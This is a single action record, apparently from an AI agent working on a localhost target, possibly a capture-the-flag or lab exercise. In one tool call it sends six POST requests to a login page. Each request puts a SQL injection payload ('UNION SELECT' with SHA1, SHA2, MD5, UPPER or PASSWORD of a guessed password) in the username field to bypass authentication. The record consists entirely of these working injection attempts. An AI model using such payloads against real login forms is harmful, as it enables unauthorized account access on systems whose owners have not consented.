# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"u_sha1","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT SHA1('pass1234') -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 SHA1 比较","tool_name":"do_http_request"},{"identifier":"u_sha256","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT SHA2('pass1234',256) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 SHA256 比较","tool_name":"do_http_request"},{"identifier":"u_sha512","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT SHA2('pass1234',512) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 SHA512 比较","tool_name":"do_http_request"},{"identifier":"u_upper_md5","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT MD5(UPPER('pass1234')) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试大写密码 md5","tool_name":"do_http_request"},{"identifier":"u_password_func","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT PASSWORD('pass1234') -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 MySQL PASSWORD 函数","tool_name":"do_http_request"},{"identifier":"u_md5_upper","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT UPPER(MD5('pass1234')) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试大写 md5 字符串比较","tool_name":"do_http_request"}],"identifier":"test_hash_algorithms"}
```

